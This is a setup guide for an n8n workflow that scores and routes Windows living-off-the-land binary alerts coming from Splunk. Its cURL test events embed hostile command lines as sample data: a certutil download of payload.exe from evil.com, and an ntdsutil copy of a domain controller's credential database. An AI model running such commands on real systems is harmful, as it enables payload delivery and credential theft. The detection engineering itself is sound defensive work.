# n8n LOTL Detection Workflow Setup Guide

This guide covers the complete setup of the n8n workflow that performs detection checks 2-12 after receiving LOLBin alerts from Splunk.

## Architecture Overview

```
┌─────────────────┐     Webhook      ┌─────────────────────────────────────┐
│     SPLUNK      │ ───────────────► │              n8n                    │
│                 │    (LOLBin       │                                     │
│ Check 1 only:   │     match)       │  Checks 2-12:                       │
│ - LOLBin filter │                  │  - Signature matching               │
│                 │ ◄─────────────── │  - Parent-child analysis            │
│ index=lotl_     │   REST API       │  - Binary rename detection          │
│ alerts          │   (lookups +     │  - Host/user/time context           │
│                 │    write back)   │  - Path/cmdline analysis            │
└─────────────────┘                  │  - Baseline stats                   │
                                     │  - Threat intel matching            │
                                     │  - Risk aggregation                 │
                                     │  - Action routing                   │
                                     └─────────────────────────────────────┘
```

## Prerequisites

- n8n installed and running (same server as Splunk or network accessible)
- Splunk REST API access (port 8089 by default)
- Splunk authentication token with permissions to:
  - Execute searches
  - Read lookup files
  - Write to `lotl_alerts` index

## Step 1: Create Splunk Authentication Token

1. Log into Splunk
2. Navigate to **Settings → Tokens** (or **Settings → Users and Authentication → Tokens**)
3. Click **New Token**
4. Configure:
   - **User**: admin (or service account)
   - **Audience**: n8n
   - **Expiration**: Set appropriate expiration
5. Copy the generated token

## Step 2: Create the Alert Index

In Splunk, create the output index for analysis results:

```spl
| rest /services/data/indexes 
| search title="lotl_alerts"
```

If it doesn't exist, create via Settings → Indexes → New Index:
- **Index Name**: `lotl_alerts`
- **App**: search

## Step 3: Import the Workflow

1. Open n8n Web UI (`http://localhost:5678`)
2. Click **Workflows → Import from File**
3. Select `workflows/n8n/lotl_detection_workflow.json`
4. Review the imported workflow

## Step 4: Update Splunk Connection Settings

The workflow uses Splunk REST API calls. Update these in each HTTP Request node:

### Required Updates

1. **Splunk URL**: Update `https://172.17.0.1:8089` to your Splunk server address
2. **Authorization Token**: Replace the Bearer token with your generated token

### Nodes to Update

| Node Name | Purpose |
|-----------|---------|
| Fetch Signature Patterns | Load signature_scores.csv |
| Fetch Parent-Child Anomalies | Load parent_child_anomalies.csv |
| Fetch Asset Context | Load assets.csv |
| Fetch Identity Context | Load identities.csv |
| Fetch Baseline Stats | Load baseline_stats.csv |
| Fetch Threat Intel | Load threat_intel.csv |
| Fetch Change Windows | Load change_windows.csv |
| Write Results to Splunk | Write results to lotl_alerts index |

### How to Update Each Node

1. Double-click the node
2. Update the **URL** field with your Splunk server
3. Update the **Authorization** header with your token:
   ```
   Bearer YOUR_SPLUNK_TOKEN_HERE
   ```
4. Save

## Step 5: Activate the Workflow

1. Click the toggle in the top-right to activate the workflow
2. Note the webhook URL: `http://<n8n-host>:5678/webhook/lotl-detection`

## Workflow Node Reference

### Workflow Flow Diagram

```mermaid
flowchart TB
    subgraph Input["📥 Input"]
        W[Webhook Trigger]
        N[Normalize Event Data]
    end
    
    subgraph Lookups["📊 Sequential Lookup Fetch"]
        L1[Fetch Signature Patterns]
        L2[Fetch Parent-Child Anomalies]
        L3[Fetch Asset Context]
        L4[Fetch Identity Context]
        L5[Fetch Baseline Stats]
        L6[Fetch Threat Intel]
        L7[Fetch Change Windows]
    end
    
    subgraph Analysis["🔍 Analysis"]
        E[Execute All Detection Checks]
    end
    
    subgraph Routing["🚦 Routing"]
        R1{Route: ESCALATE_IR?}
        R2{Route: TIER2?}
    end
    
    subgraph Output["📤 Output"]
        F[Format Alert]
        S[Write Results to Splunk]
        LOG[Log Execution Summary]
    end
    
    W --> N --> L1 --> L2 --> L3 --> L4 --> L5 --> L6 --> L7 --> E
    E --> R1
    R1 -->|Yes| F
    R1 -->|No| R2
    R2 -->|Yes| F
    R2 -->|No| F
    F --> S --> LOG
```

### Node Descriptions

| Node | Type | Purpose |
|------|------|---------|
| Webhook - Receive LOLBin Alert | Webhook | Receives POST from Splunk webhook alert |
| Normalize Event Data | Code | Extracts and normalizes fields from Splunk payload |
| Fetch Signature Patterns | HTTP Request | Queries Splunk for signature_scores.csv |
| Fetch Parent-Child Anomalies | HTTP Request | Queries Splunk for parent_child_anomalies.csv |
| Fetch Asset Context | HTTP Request | Queries Splunk for assets.csv |
| Fetch Identity Context | HTTP Request | Queries Splunk for identities.csv |
| Fetch Baseline Stats | HTTP Request | Queries Splunk for baseline_stats.csv |
| Fetch Threat Intel | HTTP Request | Queries Splunk for threat_intel.csv |
| Fetch Change Windows | HTTP Request | Queries Splunk for change_windows.csv |
| Execute All Detection Checks | Code | **Core logic** - performs checks 2-12 |
| Route: ESCALATE_IR? | If | Routes critical alerts |
| Route: TIER2? | If | Routes high-priority alerts |
| Format Alert | Code | Formats alert based on severity |
| Write Results to Splunk | HTTP Request | Writes to lotl_alerts index |
| Log Execution Summary | Code | Logs to n8n execution history |

## Detection Checks Performed by n8n

| Check | Description | Risk Points |
|-------|-------------|-------------|
| 2 | Signature pattern matching | +40-80 (stackable) |
| 3 | Parent-child process anomalies | +40-50 |
| 4 | Binary rename detection | +50 |
| 5 | Host context (criticality) | +0-30, ×1.0-2.0 |
| 6 | User context (privileges) | +0-35 |
| 7 | Time context (business hours) | -10 to +15 |
| 8 | Execution path analysis | +0-20 |
| 9 | Command-line length | +0-25 |
| 10 | Statistical baseline | +0-25 |
| 11 | Threat intelligence | +0-70 |
| 12 | Risk aggregation + action | Σ × modifier |

## Risk Thresholds

| Risk Score | Action | Severity |
|------------|--------|----------|
| < 20 | AUTO_CLOSE | INFO |
| 20-39 | TIER1_REVIEW | LOW |
| 40-69 | TIER1_INVESTIGATE | MEDIUM |
| 70-99 | TIER2_INVESTIGATE | HIGH |
| ≥ 100 | ESCALATE_IR | CRITICAL |

**Note**: TI match (critical + high confidence) forces ESCALATE_IR regardless of score.

## Testing the Workflow

### Manual Test via cURL

```bash
curl -X POST http://localhost:5678/webhook/lotl-detection \
  -H "Content-Type: application/json" \
  -d '{
    "result": {
      "_time": "2025-01-15T03:22:15.000+02:00",
      "host": "DC01",
      "User": "CONTOSO\\admin.john",
      "Image": "C:\\Windows\\System32\\ntdsutil.exe",
      "binary_name": "ntdsutil.exe",
      "lolbin_category": "credential_access",
      "risk_base": "10",
      "CommandLine": "ntdsutil \"ac i ntds\" \"ifm\" \"create full c:\\temp\\ntds\"",
      "ParentImage": "C:\\Windows\\System32\\cmd.exe",
      "OriginalFileName": "ntdsutil.exe",
      "ProcessId": "4521",
      "ParentProcessId": "3892",
      "IntegrityLevel": "High",
      "CurrentDirectory": "C:\\Windows\\System32\\"
    }
  }'
```

**Expected result**: ESCALATE_IR (ntdsutil + credential_access on DC)

### Test with certutil Download

```bash
curl -X POST http://localhost:5678/webhook/lotl-detection \
  -H "Content-Type: application/json" \
  -d '{
    "result": {
      "host": "DC01",
      "User": "CORP\\administrator",
      "Image": "C:\\Windows\\System32\\certutil.exe",
      "binary_name": "certutil.exe",
      "CommandLine": "certutil.exe -urlcache -split -f http://evil.com/payload.exe",
      "ParentImage": "C:\\Windows\\System32\\cmd.exe",
      "lolbin_category": "download",
      "risk_base": 25
    }
  }'
```

### Verify in Splunk

After workflow execution, check results in Splunk:

```spl
index=lotl_alerts sourcetype=lotl:detection:result
| table _time, host, user, binary, total_risk, action, severity
| sort - _time
```

## Troubleshooting

### Common Issues

| Issue | Cause | Solution |
|-------|-------|----------|
| Connection refused | Splunk REST API unreachable | Check URL, firewall, Splunk status |
| 401 Unauthorized | Invalid/expired token | Generate new Splunk token |
| Empty lookup results | Lookups not uploaded | Upload CSVs to Splunk |
| Webhook not triggering | Workflow not active | Toggle workflow to active |
| Risk always 0 | Lookup field mismatch | Verify field names in lookups |
| SSL certificate error | Self-signed cert | Enable "Allow Unauthorized Certificates" in nodes |

### Test Splunk API Connectivity

```bash
# Test lookup query
curl -k -X POST "https://YOUR_SPLUNK:8089/services/search/jobs" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -d 'search=| inputlookup lolbins.csv | head 3' \
  -d 'output_mode=json' \
  -d 'exec_mode=oneshot'
```

### Test Splunk Write

```bash
curl -k -X POST "https://YOUR_SPLUNK:8089/services/receivers/simple?index=lotl_alerts&sourcetype=lotl:detection:result&source=n8n:lotl_workflow" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -d '{"test": "hello from n8n", "severity": "INFO"}'
```

### Debug Mode

View execution logs in n8n:
1. Go to **Executions** tab
2. Click on a failed execution
3. Inspect each node's input/output

## Production Considerations

### Security

- [ ] Use HTTPS for n8n (reverse proxy with TLS)
- [ ] Configure webhook authentication
- [ ] Use Splunk tokens with minimal required permissions
- [ ] Restrict network access to n8n webhook

### Performance

- Average processing time: ~200-500ms per event
- For high-volume environments, consider:
  - Batching events
  - Caching lookups in n8n
  - Using HEC for writing results

### Monitoring

- Enable n8n execution logging
- Create Splunk dashboard for workflow health
- Set up alerts for workflow failures

## Production Checklist

- [ ] HTTPS enabled for webhook endpoint
- [ ] Splunk token with appropriate permissions
- [ ] Webhook authentication configured
- [ ] Error alerting configured in n8n
- [ ] Backup of workflow exported
- [ ] Monitoring dashboard created
- [ ] Runbook documented for SOC

## Related Files

- `lotl_detection_workflow.json` - The workflow to import
- `../splunk/SPLUNK_WEBHOOK_SETUP.md` - Splunk alert configuration
- `../../docs/LOTL_Detection_Framework.md` - Full detection framework reference
